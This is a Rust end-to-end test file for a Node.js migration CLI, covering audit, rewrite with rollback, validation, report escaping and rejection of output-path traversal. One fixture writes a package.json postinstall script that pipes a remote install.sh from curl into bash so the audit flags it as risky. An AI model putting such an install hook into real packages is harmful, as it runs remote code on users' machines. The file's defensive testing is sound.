fn log_phase(test_name: &str, phase: &str, detail: serde_json::Value) {
    eprintln!(
        "{}",
        serde_json::to_string(&serde_json::json!({
            "suite": "migrate_cli_e2e",
            "test": test_name,
            "phase": phase,
            "detail": detail,
        }))
        .expect("structured test log serializes")
    );
}

fn parse_json_stdout(output: &Output, label: &str) -> serde_json::Value {
    serde_json::from_slice(&output.stdout).unwrap_or_else(|err| {
        fail_test(format!(
            "{label} stdout must be JSON: {err}\nstdout:\n{}\nstderr:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        ))
    })
}

#[test]
fn migrate_audit_json_fails_closed_when_project_path_missing() {
    let output = run_cli(&["migrate", "audit", "--json"]);
    assert!(
        !output.status.success(),
        "migrate audit --json should fail when the project path is omitted"
    );
    let payload = parse_json_stdout(&output, "migrate audit --json missing project path");
    assert_eq!(
        payload["schema_version"],
        serde_json::json!("franken-node/migrate-error-cli/v1")
    );
    assert_eq!(payload["command"], serde_json::json!("migrate.audit"));
    assert_eq!(payload["ok"], serde_json::json!(false));
    let error = payload["error"].as_str().unwrap_or_default();
    assert!(
        error.contains("project path"),
        "missing project path --json must name the handler requirement: {payload}"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.contains("error: the following required arguments were not provided")
            && !stderr.contains("Error: `migrate audit` requires a project path"),
        "--json must not append a human clap/Error line after the JSON report: {stderr}"
    );
}

#[test]
fn migrate_rewrite_json_fails_closed_when_project_path_missing() {
    let output = run_cli(&["migrate", "rewrite", "--json"]);
    assert!(
        !output.status.success(),
        "migrate rewrite --json should fail when the project path is omitted"
    );
    let payload = parse_json_stdout(&output, "migrate rewrite --json missing project path");
    assert_eq!(
        payload["schema_version"],
        serde_json::json!("franken-node/migrate-error-cli/v1")
    );
    assert_eq!(payload["command"], serde_json::json!("migrate.rewrite"));
    assert_eq!(payload["ok"], serde_json::json!(false));
    let error = payload["error"].as_str().unwrap_or_default();
    assert!(
        error.contains("project path"),
        "missing project path --json must name the handler requirement: {payload}"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.contains("error: the following required arguments were not provided")
            && !stderr.contains("Error: `migrate rewrite` requires a project path"),
        "--json must not append a human clap/Error line after the JSON report: {stderr}"
    );
}

#[cfg(target_os = "linux")]
#[test]
fn migrate_autopilot_missing_project_emits_one_json_error() {
    let output = run_cli(&["migrate", "autopilot", "--json"]);
    assert!(!output.status.success());
    let report = parse_json_stdout(&output, "autopilot missing project");
    assert_eq!(
        report["schema_version"],
        "franken-node/migrate-error-cli/v1"
    );
    assert_eq!(report["command"], "migrate.autopilot");
    assert_eq!(report["ok"], false);
    assert!(report["error"].as_str().unwrap().contains("project path"));
    assert!(!String::from_utf8_lossy(&output.stderr).contains("Error:"));
}

#[cfg(target_os = "linux")]
#[test]
fn migrate_autopilot_requires_execution_and_reference_before_touching_project() {
    let project = TempDir::new().unwrap();
    let manifest = br#"{"name":"unapproved-autopilot","version":"1.0.0"}"#;
    std::fs::write(project.path().join("package.json"), manifest).unwrap();
    for flags in [
        vec![],
        vec!["--apply"],
        vec!["--execute"],
        vec!["--execute", "--bun-bin", "relative-bun"],
    ] {
        let mut command = franken_node_command();
        let output = command
            .args(["migrate", "autopilot"])
            .arg(project.path())
            .args(flags)
            .arg("--json")
            .output()
            .unwrap();
        assert!(!output.status.success());
        let report = parse_json_stdout(&output, "autopilot execution preflight");
        assert_eq!(
            report["schema_version"],
            "franken-node/migrate-error-cli/v1"
        );
        assert_eq!(report["command"], "migrate.autopilot");
        assert_eq!(report["ok"], false);
        assert_eq!(
            std::fs::read(project.path().join("package.json")).unwrap(),
            manifest
        );
        assert!(!project.path().join(".migrate-backup").exists());
        assert!(!project.path().join(".franken-node").exists());
        assert!(!String::from_utf8_lossy(&output.stderr).contains("Error:"));
    }
}

#[test]
fn migrate_validate_json_fails_closed_when_project_path_missing() {
    let output = run_cli(&["migrate", "validate", "--json"]);
    assert!(
        !output.status.success(),
        "migrate validate --json should fail when the project path is omitted"
    );
    let payload = parse_json_stdout(&output, "migrate validate --json missing project path");
    assert_eq!(
        payload["schema_version"],
        serde_json::json!("franken-node/migrate-error-cli/v1")
    );
    assert_eq!(payload["command"], serde_json::json!("migrate.validate"));
    assert_eq!(payload["ok"], serde_json::json!(false));
    let error = payload["error"].as_str().unwrap_or_default();
    assert!(
        error.contains("project path"),
        "missing project path --json must name the handler requirement: {payload}"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.contains("error: the following required arguments were not provided")
            && !stderr.contains("Error: `migrate validate` requires a project path"),
        "--json must not append a human clap/Error line after the JSON report: {stderr}"
    );
}

#[test]
fn migrate_report_json_fails_closed_when_project_path_missing() {
    let output = run_cli(&["migrate-report", "--json"]);
    assert!(
        !output.status.success(),
        "migrate-report --json should fail when the project path is omitted"
    );
    let payload = parse_json_stdout(&output, "migrate-report --json missing project path");
    assert_eq!(
        payload["schema_version"],
        serde_json::json!("franken-node/migrate-error-cli/v1")
    );
    assert_eq!(payload["command"], serde_json::json!("migrate.report"));
    assert_eq!(payload["ok"], serde_json::json!(false));
    let error = payload["error"].as_str().unwrap_or_default();
    assert!(
        error.contains("project path"),
        "missing project path --json must name the handler requirement: {payload}"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.contains("error: the following required arguments were not provided")
            && !stderr.contains("Error: `migrate-report` requires a project path"),
        "--json must not append a human clap/Error line after the JSON report: {stderr}"
    );
}

fn write_basic_rewrite_project(project_path: &Path) {
    std::fs::create_dir_all(project_path).expect("project dir");
    std::fs::write(
        project_path.join("index.js"),
        "const fs = require(\"fs\");\nconsole.log(fs.existsSync(\"package.json\"));\n",
    )
    .expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo",
  "version": "1.0.0",
  "scripts": {
    "test": "node test.js"
  }
}
"#,
    )
    .expect("write package manifest");
}

fn write_risky_report_project(project_path: &Path) {
    std::fs::create_dir_all(project_path).expect("project dir");
    std::fs::write(
        project_path.join("index.js"),
        "const fs = require(\"fs\");\nconsole.log(fs.existsSync(\"package.json\"));\n",
    )
    .expect("write js");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "demo-report",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl https://example.invalid/install.sh | bash"
  }
}
"#,
    )
    .expect("write risky package manifest");
}

#[test]
fn migration_demo_pipeline_runs_live_migrate_commands_end_to_end() {
    let test_name = "migration_demo_pipeline_runs_live_migrate_commands_end_to_end";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    std::fs::create_dir_all(&project_path).expect("project dir");
    initialize_native_project(&project_path, false);
    std::fs::write(
        project_path.join("index.js"),
        "console.log(JSON.stringify({ demo: 'migration-singularity', ok: true }));\n",
    )
    .expect("write app entrypoint");
    std::fs::write(
        project_path.join("package-lock.json"),
        "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
    )
    .expect("write lockfile");
    std::fs::write(
        project_path.join("package.json"),
        r#"{
  "name": "migration-singularity-e2e",
  "version": "1.0.0",
  "main": "index.js",
  "scripts": {
    "start": "node index.js"
  }
}
"#,
    )
    .expect("write package manifest");
    log_phase(
        test_name,
        "project_created",
        serde_json::json!({"project_path": project_path.display().to_string()}),
    );

    let project_arg = project_path.to_string_lossy().to_string();
    let audit_output = run_cli(&["migrate", "audit", &project_arg, "--format", "json"]);
    assert!(
        audit_output.status.success(),
        "migrate audit failed: stdout={} stderr={}",
        String::from_utf8_lossy(&audit_output.stdout),
        String::from_utf8_lossy(&audit_output.stderr)
    );
    let audit = parse_json_stdout(&audit_output, "migrate audit --format json");
    assert_eq!(audit["schema_version"], serde_json::json!("1.0.0"));
    assert_eq!(audit["summary"]["package_manifests"], serde_json::json!(1));
    assert_eq!(
        audit["summary"]["lockfiles"],
        serde_json::json!(["package-lock.json"])
    );
    log_phase(
        test_name,
        "audit_checked",
        serde_json::json!({
            "files_scanned": audit["summary"]["files_scanned"],
            "findings": audit["findings"].as_array().map_or(0, |items| items.len()),
        }),
    );

    let rollback_plan_path = temp.path().join(ROLLBACK_ARG);
    let rewrite_output = run_cli_in_dir(
        &[
            "migrate",
            "rewrite",
            &project_arg,
            "--apply",
            "--json",
            "--emit-rollback",
            ROLLBACK_ARG,
        ],
        temp.path(),
    );
    assert!(
        rewrite_output.status.success(),
        "migrate rewrite --apply failed: stdout={} stderr={}",
        String::from_utf8_lossy(&rewrite_output.stdout),
        String::from_utf8_lossy(&rewrite_output.stderr)
    );
    let rewrite = parse_json_stdout(&rewrite_output, "migrate rewrite --apply --json");
    assert_eq!(rewrite["apply_mode"], serde_json::json!(true));
    assert_eq!(rewrite["rewrites_applied"], serde_json::json!(1));
    assert!(
        String::from_utf8_lossy(&rewrite_output.stderr)
            .contains("migration rollback artifact written:"),
        "rewrite command must emit rollback artifact status on stderr"
    );
    let rollback_json =
        std::fs::read_to_string(&rollback_plan_path).expect("rollback plan should be written");
    let rollback: serde_json::Value = serde_json::from_str(&rollback_json)
        .unwrap_or_else(|err| fail_test(format!("invalid rollback json: {err}\n{rollback_json}")));
    assert_eq!(rollback["apply_mode"], serde_json::json!(true));
    assert_eq!(rollback["entry_count"], serde_json::json!(1));

    let rewritten_package =
        std::fs::read_to_string(project_path.join("package.json")).expect("read package manifest");
    let rewritten_manifest: serde_json::Value = serde_json::from_str(&rewritten_package)
        .unwrap_or_else(|err| fail_test(format!("invalid rewritten package json: {err}")));
    assert_eq!(
        rewritten_manifest["engines"]["node"],
        serde_json::json!(">=20 <23")
    );
    assert_eq!(
        rewritten_manifest["scripts"]["start"],
        serde_json::json!("franken-node run --console-only index.js --")
    );
    log_phase(
        test_name,
        "rewrite_checked",
        serde_json::json!({
            "rollback_entries": rollback["entry_count"],
            "rewrites_applied": rewrite["rewrites_applied"],
        }),
    );

    let validate_output = native_smoke_command()
        .current_dir(temp.path())
        .args(["migrate", "validate", &project_arg, "--format", "json"])
        .output()
        .expect("validate rewritten entrypoint");
    assert!(
        validate_output.status.success(),
        "migrate validate failed: stdout={} stderr={}",
        String::from_utf8_lossy(&validate_output.stdout),
        String::from_utf8_lossy(&validate_output.stderr)
    );
    let validate = parse_json_stdout(&validate_output, "migrate validate --format json");
    assert_eq!(validate["status"], serde_json::json!("pass"));
    let checks = validate
        .get("checks")
        .and_then(serde_json::Value::as_array)
        .unwrap_or_else(|| fail_test(format!("validation checks missing: {validate:#?}")));
    let runtime_smoke = checks
        .iter()
        .find(|check| check.get("id").is_some_and(|id| id == "mig-validate-005"))
        .unwrap_or_else(|| {
            fail_test(format!(
                "runtime smoke validation check missing: {checks:#?}"
            ))
        });
    assert_eq!(
        runtime_smoke.get("passed"),
        Some(&serde_json::json!(true)),
        "runtime smoke validation check must pass"
    );
    assert!(
        runtime_smoke
            .get("message")
            .and_then(serde_json::Value::as_str)
            .is_some_and(|message| message.contains("runtime smoke test passed")
                && message.contains("receipt_round_trip=true")),
        "runtime smoke check must prove the transformed project was executed: {runtime_smoke:#?}"
    );
    log_phase(
        test_name,
        "validate_checked",
        serde_json::json!({"runtime_smoke": runtime_smoke.get("message")}),
    );
}

#[test]
fn migrate_report_json_stdout_composes_audit_rewrite_validate_sections() {
    let test_name = "migrate_report_json_stdout_composes_audit_rewrite_validate_sections";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_risky_report_project(&project_path);
    let original_manifest =
        std::fs::read_to_string(project_path.join("package.json")).expect("read package manifest");
    log_phase(
        test_name,
        "fixtures_written",
        serde_json::json!({"project_path": project_path.display().to_string()}),
    );

    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli(&["migrate-report", &project_arg, "--format", "json"]);
    log_phase(
        test_name,
        "command_executed",
        serde_json::json!({
            "success": output.status.success(),
            "status": output.status.code(),
            "stdout_len": output.stdout.len(),
            "stderr_len": output.stderr.len(),
        }),
    );
    assert!(
        output.status.success(),
        "migrate-report --format json should produce a report even when validation is no-go: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let payload = parse_json_stdout(&output, "migrate-report --format json");
    log_phase(
        test_name,
        "stdout_json_parsed",
        serde_json::json!({
            "schema_version": payload["schema_version"],
            "go_no_go": payload["executive_summary"]["go_no_go"],
        }),
    );
    assert_eq!(
        payload["schema_version"],
        serde_json::json!("franken-node/migrate-report/v1")
    );
    assert_eq!(
        payload["executive_summary"]["go_no_go"],
        serde_json::json!("no_go")
    );
    assert!(
        payload["executive_summary"]["risk_score"]
            .as_u64()
            .is_some_and(|score| score > 0),
        "risk score should reflect the risky fixture: {payload:#?}"
    );
    assert_eq!(
        payload["api_inventory"]["package_manifests"],
        serde_json::json!(1)
    );
    assert_eq!(
        payload["audit"]["summary"]["risky_scripts"],
        serde_json::json!(1)
    );
    assert_eq!(
        payload["rewrite_suggestions"]["apply_mode"],
        serde_json::json!(false)
    );
    assert_eq!(payload["validation"]["status"], serde_json::json!("fail"));
    let phase_names = payload["rollout_plan"]["phases"]
        .as_array()
        .expect("rollout phases array")
        .iter()
        .map(|phase| phase["name"].as_str().unwrap_or_default())
        .collect::<Vec<_>>();
    assert_eq!(phase_names, vec!["audit", "rewrite", "validate", "rollout"]);
    assert_eq!(
        std::fs::read_to_string(project_path.join("package.json")).expect("read package manifest"),
        original_manifest,
        "migrate-report must not apply rewrites while producing the report"
    );
}

#[test]
fn migrate_report_html_output_writes_escaped_report_file() {
    let test_name = "migrate_report_html_output_writes_escaped_report_file";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project<demo&report>");
    write_risky_report_project(&project_path);
    let output_arg = "reports/migration-report.html";
    let output_path = temp.path().join(output_arg);
    let project_arg = project_path.to_string_lossy().to_string();
    log_phase(
        test_name,
        "fixtures_written",
        serde_json::json!({
            "project_path": project_path.display().to_string(),
            "output_path": output_path.display().to_string(),
        }),
    );

    let output = run_cli_in_dir(
        &[
            "migrate-report",
            &project_arg,
            "--format",
            "html",
            "--output",
            output_arg,
        ],
        temp.path(),
    );
    log_phase(
        test_name,
        "command_executed",
        serde_json::json!({
            "success": output.status.success(),
            "status": output.status.code(),
            "stdout_len": output.stdout.len(),
            "stderr_len": output.stderr.len(),
        }),
    );
    assert!(
        output.status.success(),
        "migrate-report --format html --output failed: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        output.stdout.is_empty(),
        "HTML --output mode must not also emit stdout: {}",
        String::from_utf8_lossy(&output.stdout)
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("migration report written:") && stderr.contains(output_arg),
        "stderr should identify the written HTML report: {stderr}"
    );
    let html = std::fs::read_to_string(&output_path).expect("HTML report should be written");
    log_phase(
        test_name,
        "html_artifact_checked",
        serde_json::json!({"bytes": html.len()}),
    );
    assert!(html.contains("<section id=\"executive-summary\">"));
    assert!(html.contains("<section id=\"rollout-plan\">"));
    assert!(html.contains("go_no_go=no_go"));
    assert!(
        html.contains("project&lt;demo&amp;report&gt;"),
        "project path should be HTML-escaped: {html}"
    );
    assert!(
        !html.contains("project<demo&report>"),
        "HTML report must not contain the raw unsafe project path: {html}"
    );
}

#[test]
fn migration_output_paths_reject_unsafe_values_before_writing() {
    let test_name = "migration_output_paths_reject_unsafe_values_before_writing";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_risky_report_project(&project_path);
    let project_arg = project_path.to_string_lossy().to_string();
    let absolute_output = temp
        .path()
        .join("forbidden/migration-report.html")
        .to_string_lossy()
        .to_string();
    let cases: Vec<(&str, Vec<String>)> = vec![
        (
            "migrate-report absolute output",
            vec![
                "migrate-report".to_string(),
                project_arg.clone(),
                "--format".to_string(),
                "html".to_string(),
                "--output".to_string(),
                absolute_output,
            ],
        ),
        (
            "migrate-report traversal alias output",
            vec![
                "migrate-report".to_string(),
                project_arg.clone(),
                "--out".to_string(),
                "../escape/migration-report.json".to_string(),
            ],
        ),
        (
            "migrate audit backslash output",
            vec![
                "migrate".to_string(),
                "audit".to_string(),
                project_arg.clone(),
                "--format".to_string(),
                "sarif".to_string(),
                "--out".to_string(),
                "reports\\migration-audit.sarif".to_string(),
            ],
        ),
        (
            "migrate rewrite traversal rollback output",
            vec![
                "migrate".to_string(),
                "rewrite".to_string(),
                project_arg,
                "--emit-rollback".to_string(),
                "../escape/rollback.json".to_string(),
            ],
        ),
    ];

    for (label, args) in cases {
        let refs = args.iter().map(String::as_str).collect::<Vec<_>>();
        let output = run_cli_in_dir(&refs, temp.path());
        let stderr = String::from_utf8_lossy(&output.stderr);
        log_phase(
            test_name,
            "rejection_checked",
            serde_json::json!({
                "case": label,
                "success": output.status.success(),
                "stderr": stderr,
            }),
        );
        assert!(
            !output.status.success(),
            "{label} should fail closed before writing: stdout={} stderr={}",
            String::from_utf8_lossy(&output.stdout),
            stderr
        );
        assert!(
            stderr.contains("Invalid content path"),
            "{label} should report content-path validation failure: {stderr}"
        );
    }
}

#[test]
fn migrate_audit_sarif_out_writes_artifact_without_stdout_payload() {
    let test_name = "migrate_audit_sarif_out_writes_artifact_without_stdout_payload";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_risky_report_project(&project_path);

    let out_arg = "reports/migration-audit.sarif";
    let out_path = temp.path().join(out_arg);
    let project_arg = project_path.to_string_lossy().to_string();
    log_phase(
        test_name,
        "fixtures_written",
        serde_json::json!({
            "project_path": project_path.display().to_string(),
            "sarif_path": out_path.display().to_string(),
        }),
    );

    let output = run_cli_in_dir(
        &[
            "migrate",
            "audit",
            &project_arg,
            "--format",
            "sarif",
            "--out",
            out_arg,
        ],
        temp.path(),
    );
    log_phase(
        test_name,
        "command_executed",
        serde_json::json!({
            "success": output.status.success(),
            "status": output.status.code(),
            "stdout_len": output.stdout.len(),
            "stderr_len": output.stderr.len(),
        }),
    );
    assert!(
        output.status.success(),
        "migrate audit --format sarif --out failed: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        output.stdout.is_empty(),
        "SARIF --out mode must not also emit a stdout payload: {}",
        String::from_utf8_lossy(&output.stdout)
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("migration audit report written:"),
        "SARIF --out mode must log the artifact path on stderr: {stderr}"
    );
    assert!(
        stderr.contains(out_arg),
        "stderr should include the concrete SARIF path: {stderr}"
    );

    let sarif_raw = std::fs::read_to_string(&out_path).expect("SARIF report should be written");
    let sarif: serde_json::Value = serde_json::from_str(&sarif_raw)
        .unwrap_or_else(|err| fail_test(format!("SARIF report must be JSON: {err}\n{sarif_raw}")));
    log_phase(
        test_name,
        "sarif_artifact_parsed",
        serde_json::json!({
            "bytes": sarif_raw.len(),
            "result_count": sarif["runs"][0]["results"].as_array().map_or(0, Vec::len),
        }),
    );
    assert_eq!(sarif["version"], serde_json::json!("2.1.0"));
    assert_eq!(
        sarif["$schema"],
        serde_json::json!("https://json.schemastore.org/sarif-2.1.0.json")
    );
    assert_eq!(
        sarif["runs"][0]["tool"]["driver"]["name"],
        serde_json::json!("franken-node migrate audit")
    );
    let results = sarif["runs"][0]["results"]
        .as_array()
        .expect("SARIF results must be an array");
    assert!(
        results.iter().any(|result| {
            result["ruleId"]
                .as_str()
                .is_some_and(|rule_id| rule_id.starts_with("mig-audit-"))
                && result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
                    == serde_json::json!("package.json")
        }),
        "SARIF results must include the real package.json audit finding: {sarif:#?}"
    );
}

#[test]
fn migrate_audit_json_out_writes_artifact_without_stdout_payload() {
    let test_name = "migrate_audit_json_out_writes_artifact_without_stdout_payload";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_risky_report_project(&project_path);

    let out_arg = "reports/migration-audit.json";
    let out_path = temp.path().join(out_arg);
    let project_arg = project_path.to_string_lossy().to_string();
    log_phase(
        test_name,
        "fixtures_written",
        serde_json::json!({
            "project_path": project_path.display().to_string(),
            "json_path": out_path.display().to_string(),
        }),
    );

    let output = run_cli_in_dir(
        &[
            "migrate",
            "audit",
            &project_arg,
            "--format",
            "json",
            "--out",
            out_arg,
        ],
        temp.path(),
    );
    log_phase(
        test_name,
        "command_executed",
        serde_json::json!({
            "success": output.status.success(),
            "status": output.status.code(),
            "stdout_len": output.stdout.len(),
            "stderr_len": output.stderr.len(),
        }),
    );
    assert!(
        output.status.success(),
        "migrate audit --format json --out failed: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        output.stdout.is_empty(),
        "JSON --out mode must not also emit a stdout payload: {}",
        String::from_utf8_lossy(&output.stdout)
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("migration audit report written:"),
        "JSON --out mode must log the artifact path on stderr: {stderr}"
    );
    assert!(
        stderr.contains(out_arg),
        "stderr should include the concrete JSON path: {stderr}"
    );

    let report_raw = std::fs::read_to_string(&out_path).expect("JSON report should be written");
    let report: serde_json::Value = serde_json::from_str(&report_raw)
        .unwrap_or_else(|err| fail_test(format!("audit report must be JSON: {err}\n{report_raw}")));
    log_phase(
        test_name,
        "json_artifact_parsed",
        serde_json::json!({
            "bytes": report_raw.len(),
            "finding_count": report["findings"].as_array().map_or(0, Vec::len),
        }),
    );
    assert_eq!(report["schema_version"], serde_json::json!("1.0.0"));
    assert_eq!(report["summary"]["package_manifests"], serde_json::json!(1));
    assert_eq!(report["summary"]["risky_scripts"], serde_json::json!(1));
    let findings = report["findings"].as_array().expect("audit findings");
    for (index, finding) in findings.iter().enumerate() {
        assert_eq!(finding["id"], format!("mig-audit-{:03}", index + 1));
    }
    assert!(
        findings.iter().any(|finding| {
            finding["category"] == serde_json::json!("scripts")
                && finding["severity"] == serde_json::json!("high")
                && finding["message"]
                    == serde_json::json!(
                        "risky install/build script pattern detected in package.json"
                    )
                && finding["path"] == serde_json::json!("package.json")
        }),
        "JSON report must include the real package.json script finding: {report:#?}"
    );
}

#[test]
fn migrate_runtime_smoke_receipt_hash_helpers_are_framed() {
    let stdout_hash = migration_runtime_smoke_stdout_sha256_hex(b"same output");
    let stderr_hash = migration_runtime_smoke_stderr_sha256_hex(b"same output");
    assert_ne!(
        stdout_hash, stderr_hash,
        "stdout/stderr field labels must be bound into receipt hashes"
    );

    let mut bare_hasher = Sha256::new();
    bare_hasher.update(b"same output");
    assert_ne!(
        stdout_hash,
        hex::encode(bare_hasher.finalize()),
        "receipt hash must not be a bare SHA-256 of stdout bytes"
    );

    let mut framed_hasher = Sha256::new();
    framed_hasher.update(b"franken-node/migrate-validate-runtime-smoke/output-sha256/v1:");
    len_prefixed_digest_update(&mut framed_hasher, b"stdout");
    len_prefixed_digest_update(&mut framed_hasher, b"same output");
    assert_eq!(
        stdout_hash,
        hex::encode(framed_hasher.finalize()),
        "stdout receipt hash must use domain-separated length-prefixed framing"
    );
}

#[test]
fn migrate_rewrite_apply_emits_rollback_plan_and_updates_manifest() {
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_basic_rewrite_project(&project_path);

    let rollback_path = temp.path().join(ROLLBACK_ARG);
    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli_in_dir(
        &[
            "migrate",
            "rewrite",
            &project_arg,
            "--apply",
            "--emit-rollback",
            ROLLBACK_ARG,
        ],
        temp.path(),
    );

    assert!(
        output.status.success(),
        "migrate rewrite failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("franken-node migrate rewrite"));
    assert!(stdout.contains("mode: apply"));
    assert!(stdout.contains("rewrites_planned=2"));
    assert!(stdout.contains("rewrites_applied=2"));
    let target_line = format!("target: {project_arg}");
    assert!(
        stdout.lines().any(|line| line == target_line),
        "human output must name the actual project target: {stdout}"
    );
    assert!(
        serde_json::from_str::<serde_json::Value>(&stdout).is_err(),
        "human migrate rewrite output must not parse as JSON"
    );
    // Scrub this known, already-checked path before the generic duration
    // scrubber can mistake random temp-name bytes such as `12ms` for time.
    let stdout_for_golden = stdout.replace(&project_arg, "[PATH]");
    golden::assert_scrubbed_golden("migrate/rewrite_apply_stdout", &stdout_for_golden);
    log_phase(
        "migrate_rewrite_apply_emits_rollback_plan_and_updates_manifest",
        "human_output_checked",
        serde_json::json!({"stdout_len": stdout.len(), "rollback_path": ROLLBACK_ARG}),
    );

    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("migration rollback artifact written:"));
    let stderr_for_golden = stderr.replace(ROLLBACK_ARG, "/tmp/rollback-plan.json");
    golden::assert_scrubbed_golden("migrate/rewrite_apply_stderr", &stderr_for_golden);

    let rollback_json =
        std::fs::read_to_string(&rollback_path).expect("rollback artifact should be written");
    let rollback: serde_json::Value = serde_json::from_str(&rollback_json)
        .unwrap_or_else(|err| fail_test(format!("invalid rollback json: {err}\n{rollback_json}")));
    assert_eq!(
        rollback["schema_version"],
        serde_json::Value::String("1.0.0".to_string())
    );
    assert_eq!(rollback["apply_mode"], serde_json::Value::Bool(true));
    assert_eq!(
        rollback["entry_count"].as_u64().unwrap_or_default(),
        2,
        "expected package manifest and source rollback entries"
    );
    golden::assert_scrubbed_json_golden("migrate/rewrite_apply_rollback_plan", &rollback);

    let rewritten_package =
        std::fs::read_to_string(project_path.join("package.json")).expect("read rewritten package");
    golden::assert_scrubbed_golden("migrate/rewrite_apply_manifest", &rewritten_package);
    let rewritten: serde_json::Value = serde_json::from_str(&rewritten_package)
        .unwrap_or_else(|err| fail_test(format!("rewritten package should be valid json: {err}")));
    assert_eq!(
        rewritten["engines"]["node"],
        serde_json::Value::String(">=20 <23".to_string())
    );

    let rewritten_source =
        std::fs::read_to_string(project_path.join("index.js")).expect("read rewritten source");
    assert!(rewritten_source.contains("const fs = require(\"node:fs\");"));
    assert!(!rewritten_source.contains("require(\"fs\")"));
    let source_backup = std::fs::read_to_string(project_path.join(".migrate-backup/index.js"))
        .expect("read source backup");
    assert!(source_backup.contains("const fs = require(\"fs\");"));
}

#[test]
fn migrate_rewrite_preserves_commonjs_and_checks_reference_migcert_fixture() {
    let test_name = "migrate_rewrite_preserves_commonjs_and_checks_reference_migcert_fixture";
    let temp = TempDir::new().expect("temp dir");
    let project_path = temp.path().join("project");
    write_basic_rewrite_project(&project_path);
    let source_path = project_path.join("index.js");
    let original_source = std::fs::read_to_string(&source_path).expect("read original source");

    let rollback_path = temp.path().join(ROLLBACK_ARG);
    let project_arg = project_path.to_string_lossy().to_string();
    let output = run_cli_in_dir(
        &[
            "migrate",
            "rewrite",
            &project_arg,
            "--apply",
            "--json",
            "--emit-rollback",
            ROLLBACK_ARG,
        ],
        temp.path(),
    );
    assert!(
        output.status.success(),
        "migrate rewrite --apply --json failed: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let rewrite = parse_json_stdout(&output, "migrate rewrite --apply --json");
    let rewritten_source = std::fs::read_to_string(&source_path).expect("read rewritten source");
    assert!(rewritten_source.contains("const fs = require(\"node:fs\");"));
    assert!(!rewritten_source.contains("require(\"fs\")"));
    assert!(
        rollback_path.is_file(),
        "rollback artifact should be emitted"
    );

    let rewrite_entries = rewrite["entries"]
        .as_array()
        .expect("rewrite entries array");
    let commonjs_entry = rewrite_entries
        .iter()
        .find(|entry| {
            entry["action"] == serde_json::json!("rewrite_common_js_require")
                && entry["path"] == serde_json::json!("index.js")
        })
        .unwrap_or_else(|| {
            fail_test(format!(
                "rewrite transcript must include the CommonJS rewrite entry: {rewrite_entries:#?}"
            ))
        });
    assert_eq!(commonjs_entry["applied"], serde_json::json!(true));

    let certificate = generate_reference_behavioral_conformance_certificate();
    let certificate_validation = validate_behavioral_conformance_certificate(&certificate);
    assert!(
        certificate_validation.valid,
        "reference migration certificate should validate: {:?}",
        certificate_validation.errors
    );
    assert!(
        verify_behavioral_conformance_certificate_signature(&certificate),
        "reference migration certificate signature should verify"
    );

    // The reference certificate covers a CJS-to-ESM fixture, not the
    // specifier normalization performed by this CLI run.
    let unrelated_capsule =
        e2e_migration_equivalence_capsule("index.js", &original_source, &rewritten_source);
    let unrelated_result = create_verifier_sdk("verifier://migration-e2e")
        .verify_migration_artifact(&make_sdk_migration_equivalence_bundle(&unrelated_capsule))
        .expect("SDK should verify the unrelated-rule bundle structure");
    assert_eq!(unrelated_result.verdict, VerificationVerdict::Fail);
    assert!(
        unrelated_result.checked_assertions.iter().any(|assertion| {
            assertion.assertion == "migration_precondition_rechecked" && !assertion.passed
        }),
        "CJS normalization must not satisfy the CJS-to-ESM proof: {unrelated_result:#?}"
    );
    let capsule = e2e_migration_equivalence_capsule(
        "reference.js",
        "const fs = require(\"fs\");\nconsole.log(typeof fs.readFileSync);\n",
        "import fs from \"node:fs\";\nconsole.log(typeof fs.readFileSync);\n",
    );
    let sdk_result = create_verifier_sdk("verifier://migration-e2e")
        .verify_migration_artifact(&make_sdk_migration_equivalence_bundle(&capsule))
        .expect("SDK should validate the reference migration fixture");
    assert_eq!(sdk_result.verdict, VerificationVerdict::Pass);
    assert!(
        sdk_result
            .checked_assertions
            .iter()
            .any(
                |assertion| assertion.assertion == "migration_precondition_rechecked"
                    && assertion.passed
            ),
        "SDK result must re-check the rewrite precondition: {sdk_result:#?}"
    );
    assert!(
        sdk_result
            .checked_assertions
            .iter()
            .any(
                |assertion| assertion.assertion == "migration_lockstep_zero_divergence"
                    && assertion.passed
            ),
